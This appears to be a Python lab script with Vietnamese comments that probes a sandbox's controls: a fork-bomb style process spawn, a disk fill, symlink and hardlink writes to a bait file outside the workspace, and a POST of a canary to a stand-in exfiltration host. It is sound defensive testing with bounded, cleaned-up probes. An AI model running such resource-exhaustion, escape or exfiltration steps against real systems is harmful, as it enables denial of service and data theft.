"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn), "LEAKED" (lọt) hoặc chẩn đoán lỗi phép đo.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
from pathlib import Path
import subprocess
import sys
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
READ_FIXTURE = Path(__file__).resolve().with_name("read-fixture.txt")


def denied_read_probe() -> str:
    """Attempt a bounded read of a known, non-secret fixture."""
    marker = b"D24-PUBLIC-FIXTURE"
    try:
        with READ_FIXTURE.open("rb") as fixture:
            actual = fixture.read(len(marker))
    except OSError as error:
        if error.errno not in (errno.EACCES, errno.EPERM):
            raise
        print(f"denied_read: {errno.errorcode[error.errno]}: {error.strerror}", file=sys.stderr)
        return "blocked"

    if actual != marker:
        raise ValueError("denied_read: unexpected fixture content")
    return "LEAKED"


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as error:
        if error.errno != errno.EAGAIN:
            return f"error: tạo tiến trình: {error}"
        print(f"fork_bomb: EAGAIN: {error.strerror}", file=sys.stderr)
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            print(f"disk_fill: {errno.errorcode[e.errno]}: {e.strerror}", file=sys.stderr)
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    created = False
    stage = "tạo link"
    try:
        make_link(OUTSIDE, link)
        created = True
        stage = "ghi file mồi"
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as error:
        if error.errno in (errno.EACCES, errno.EPERM, errno.EROFS):
            print(f"{stage}: {errno.errorcode[error.errno]}: {error.strerror}", file=sys.stderr)
            return "blocked"
        return f"error: {stage}: {error}"
    finally:
        if created:
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist) hoặc network=none (ENETUNREACH)."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except urllib.error.HTTPError as error:
        if error.code == 403:
            print(f"exfiltration: HTTP 403: {error.reason}", file=sys.stderr)
            return "blocked"
        return f"error: {error}"
    except urllib.error.URLError as error:
        reason = error.reason
        if isinstance(reason, OSError) and reason.errno in (errno.ENETUNREACH, errno.EHOSTUNREACH):
            print(f"exfiltration: {errno.errorcode[reason.errno]}: {reason.strerror}", file=sys.stderr)
            return "blocked"
        return f"error: {error}"
    except OSError as error:
        if error.errno in (errno.ENETUNREACH, errno.EHOSTUNREACH):
            print(f"exfiltration: {errno.errorcode[error.errno]}: {error.strerror}", file=sys.stderr)
            return "blocked"
        return f"error: {error}"
